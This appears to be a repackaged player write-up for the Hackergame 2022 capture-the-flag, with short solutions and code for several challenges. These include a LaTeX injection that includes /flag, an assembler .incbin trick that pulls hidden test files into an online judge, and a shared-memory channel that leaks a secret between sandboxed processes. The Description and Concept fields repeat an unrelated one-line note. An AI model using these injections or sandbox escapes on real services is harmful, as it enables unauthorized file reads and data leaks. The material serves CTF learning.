# Hackersgam2022 Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6E4EB96295A10932`
> Repository: USTC-Hackergame/hackergame2022-writeups
> Original path: players/silentReason/silentReason_writeup.md
> Source: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/players/silentReason/silentReason_writeup.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

​ 观察发现http://{target_ip}:12022/?result=????明文发送，改为2022即可

## Concept

​ 观察发现http://{target_ip}:12022/?result=????明文发送，改为2022即可

## Objective

Reproduce the documented solution for Hackersgam2022 Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- HeiLang
- Xcaptcha
- LaTeX机器人
- 猜数字

## Tools

python, file

## Phases

### analysis: HeiLang

​ 利用Python处理字符串，实现‘|’数组功能即可；

```python
def heIntelligenceAbility(inst):
    if inst.strip() == '':
        return
    content = int(inst.split('=')[1])
    addrs = inst.split('[')[1].split(']')[0].split('|')
    for addr in addrs:
        if addr.strip():
            a[int(addr.strip())] = content
```

### analysis: Xcaptcha

​ 利用Python request，创建session，输入token后get网页内容，bs4解析后post即可

```python
import requests
import bs4

TOKEN = ""
session = requests.session()
session.get(TOKEN)

page = session.get("http://{target_ip}:10047/xcaptcha")
soup = bs4.BeautifulSoup(page.content)

captcha = [eval(x.text.split(' ')[0]) for x in soup.find_all('label')]
payload = {"captcha" + str(i + 1): captcha[i] for i in range(0, len(captcha))}

page = session.post("http://{target_ip}:10047/xcaptcha", data=payload)
answer = bs4.BeautifulSoup(page.content)
print(answer)
```

### analysis: LaTeX机器人

​ 利用catcode特性避免控制字符错误，同时利用“$$”截断，注入并include即可；

Documented artifact:
$$
\catcode `\$=12
\catcode `\#=12
\catcode `\_=12
\catcode `\&=12
$$
\include("/flag")

### analysis: 猜数字

​ 利用Java的Double.NaN性质，网页端复制submit代码进行修改；

```javascript
guess.appendChild(document.createTextNode(parseFloat())) // NaN
```

### analysis: 安全的在线评测

​ 静态文件比较简单，权限没限制，直接读取即可； ​ 动态版本权限严格，但可以利用样例在编译前生成的弱点，利用利用asm的incbin特性构建external 指针，将外部文件嵌入，并在c中extern声明即可；

Documented artifact:
.global in#
    .type   in#, @object
    .balign 8
in#:
    .incbin "data/dynamic#.in"

	.global out1
    .type   out1, @object
    .balign 8
out#:
    .incbin "data/dynamic#.out"

### analysis: 看不见的彼方

​ 利用Linux共享内存机制，进程间添加一定等待时间即可；（非预期）

```c
#include 
#include 
#include 
#include 

int main()
{
    FILE *fp = fopen("./secret", "r");
    char *secret = <REDACTED_SECRET> *)malloc(10000);
    fread(secret, 1, 10000, fp);
    fclose(fp);
    
    int shmid = shmget(0x1234, 10000, IPC_CREAT | 0666);
    char *shm = shmat(shmid, NULL, 0);
    memcpy(shm, secret, 10000);
    
    sleep(7);
    
    shmctl(shmid, IPC_RMID, NULL);
    return 0;    
}
```

### analysis: 看不见的彼方 (command 2)

​ 利用Linux共享内存机制，进程间添加一定等待时间即可；（非预期）

```c
#include 
#include 
#include 
#include 

int main()
{
    sleep(2);
    int shmid = shmget(0x1234, 10000, 0666);
    char *shm = shmat(shmid, NULL, 0);
    
    printf("%s", shm);
    return 0;
}
```

## Source

- Repository: `USTC-Hackergame/hackergame2022-writeups`
- Path: `players/silentReason/silentReason_writeup.md`
- Commit: `8dd02cd4a1e1208d9e6e2c2c84953ef85845af07`
- URL: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/players/silentReason/silentReason_writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
